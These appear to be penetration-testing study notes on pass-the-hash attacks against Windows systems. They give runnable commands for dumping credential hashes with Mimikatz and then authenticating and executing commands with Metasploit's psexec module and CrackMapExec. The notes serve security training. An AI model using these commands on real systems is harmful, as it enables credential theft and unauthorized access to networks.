# Pass-The-Hash Attacks

## Pass-The-Hash

* Pass-the-hash is an exploitation technique that involves capturing or harvesting NTLM hashes or clear-text passwords and utilizing them to authenticate with the target legitimately.
* We can use multiple tools to facilitate a Pass-The-Hash attack:
  * Metasploit PsExec module
  * Crackmapexec
* This technique will allow us to obtain access to the target system via legitimate credentials as opposed to obtaining access via service exploitation.

## Attack Flow: Pass-the-Hash Attack

### 1. **Locate User Hashes**

**Objective:** Obtain LM and NTLM hash values of user accounts from the target server.

**Tool:** `Mimikatz`

**Command:**

```bash
mimikatz.exe > privilege::debug
mimikatz.exe > sekurlsa::logonpasswords
mimikatz.exe > lsadump::sam
```

**Description:** Use Mimikatz to dump user password hashes from the SAM database and extract hashes from memory.

### 2. **Pass-the-Hash Attack Using Metasploit**

**Objective:** Exploit the target server using the PsExec module with the obtained hash values.

**Tool:** `Metasploit`

**Module:** `exploit/windows/smb/psexec`

**Commands:**

**Start Metasploit Console:**

```bash
msfconsole
```

**Select PsExec Module:**

```bash
use exploit/windows/smb/psexec
```

**Configure Module Parameters:**

```bash
set RHOSTS <target_ip>
set SMBUser <username>
set SMBPass <LM_hash:NTLM_hash>
```

**Run the Exploit:**

```bash
exploit
```

**If Exploit Fails, Set Target Option:**

```bash
set target Native\ upload
exploit
```

**Description:** Use the PsExec module to execute a pass-the-hash attack with the LM and NTLM hashes to gain access to the target server.

### 3. **Pass-the-Hash Attack Using CrackMapExec**

**Objective:** Perform the pass-the-hash attack using CrackMapExec as an alternative method.

**Tool:** `CrackMapExec`

**Commands:**

**Execute Pass-the-Hash Attack:**

```bash
crackmapexec smb <target_ip> -u <username> -H <pass_hash>
```

**Execute Commands on the Server:**

```bash
crackmapexec smb <target_ip> -u <username> -H <pass_hash> -x "Cmd"
```

**Description:** Use CrackMapExec to perform the pass-the-hash attack and execute commands on the target server.

